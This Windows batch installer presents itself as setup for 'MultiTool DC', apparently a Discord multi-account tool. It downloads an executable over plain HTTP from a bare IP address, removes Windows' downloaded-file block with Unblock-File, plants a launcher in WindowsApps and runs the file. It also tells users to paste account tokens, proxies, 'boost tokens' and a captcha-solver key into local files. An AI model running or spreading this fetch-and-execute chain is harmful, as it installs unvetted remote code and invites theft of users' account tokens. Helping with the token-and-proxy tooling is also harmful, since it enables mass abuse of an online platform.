@echo off
setlocal enabledelayedexpansion
title MultiTool DC - Windows CMD Setup

echo.
echo ==================================================
echo           MULTITOOL DC - WINDOWS SETUP            
echo ==================================================
echo [*] Checking environment and setting up MultiTool...

set "TARGET_DIR=%USERPROFILE%\Desktop\multitool"
if not exist "%USERPROFILE%\Desktop" (
    set "TARGET_DIR=%USERPROFILE%\multitool"
)

if not exist "%TARGET_DIR%\input" (
    mkdir "%TARGET_DIR%\input" >nul 2>&1
)

set "EXE_PATH=%TARGET_DIR%\multitool.exe"
del /f /q "%EXE_PATH%" 2>nul

echo [*] Downloading multitool.exe...
where curl >nul 2>&1
if %errorlevel% equ 0 (
    echo     Downloading via curl (fast mirror)...
    curl -sL --retry 3 "http://216.151.165.51:7788/download/multitool.exe" -o "%EXE_PATH%"
    if not exist "%EXE_PATH%" (
        echo     Trying GitHub CDN...
        curl -sL --retry 3 "https://raw.githubusercontent.com/madannxd-jpg/multitool-pc/main/multitool.exe" -o "%EXE_PATH%"
    )
) else (
    echo     Downloading via PowerShell...
    powershell -nop -c "$ProgressPreference = 'SilentlyContinue'; [Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12; (New-Object System.Net.WebClient).DownloadFile('http://216.151.165.51:7788/download/multitool.exe', '%EXE_PATH%')"
)

powershell -nop -c "Unblock-File '%EXE_PATH%'" >nul 2>&1

:: Create input templates
if not exist "%TARGET_DIR%\input\tokens.txt" type nul > "%TARGET_DIR%\input\tokens.txt"
if not exist "%TARGET_DIR%\input\proxies.txt" type nul > "%TARGET_DIR%\input\proxies.txt"
if not exist "%TARGET_DIR%\input\boosttoken.txt" type nul > "%TARGET_DIR%\input\boosttoken.txt"
if not exist "%TARGET_DIR%\input\config.json" echo {"keylol": ""} > "%TARGET_DIR%\input\config.json"

:: Create run.bat helper
(
    echo @echo off
    echo title MultiTool DC
    echo cd /d "%%~dp0"
    echo start multitool.exe
    echo exit
) > "%TARGET_DIR%\run.bat"

:: Add global launcher in WindowsApps
if exist "%LOCALAPPDATA%\Microsoft\WindowsApps" (
    (
        echo @echo off
        echo cd /d "%TARGET_DIR%"
        echo start multitool.exe
    ) > "%LOCALAPPDATA%\Microsoft\WindowsApps\multitool.cmd"
)

echo.
echo ==================================================
echo            INSTALLATION COMPLETED! 🎉             
echo ==================================================
echo  Location: %TARGET_DIR%
echo.
echo  👉 1. Add your tokens:
echo     %TARGET_DIR%\input\tokens.txt
echo.
echo  👉 2. Put your Captcha API Key in:
echo     %TARGET_DIR%\input\config.json  (Format: {"keylol": "YOUR_API_KEY"})
echo.
echo  👉 3. Launch MultiTool anytime by typing:
echo     multitool
echo     (or double click run.bat on your Desktop)
echo ==================================================
echo.

cd /d "%TARGET_DIR%"
start "" "%EXE_PATH%"
exit
